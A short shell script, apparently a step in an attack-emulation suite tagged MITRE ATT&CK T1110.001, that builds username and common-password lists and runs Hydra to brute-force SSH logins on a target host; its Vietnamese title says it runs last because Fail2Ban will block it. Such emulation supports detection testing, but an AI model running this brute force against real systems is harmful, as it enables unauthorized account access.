# id: T1110.001-ssh-bruteforce
# attack: T1110.001
# tactic: credential-access
# name: Brute force mật khẩu SSH bằng Hydra (chạy cuối vì sẽ bị Fail2Ban chặn)
# executor: attacker
printf 'root\nadmin\nvictim\n' > /tmp/u.txt
printf '123456\npassword\nadmin\nqwerty\nletmein\ntoor\nP@ssw0rd\nwelcome1\n' > /tmp/p.txt
timeout 90 hydra -L /tmp/u.txt -P /tmp/p.txt -t 4 -I "ssh://$TARGET" >/dev/null 2>&1 || true
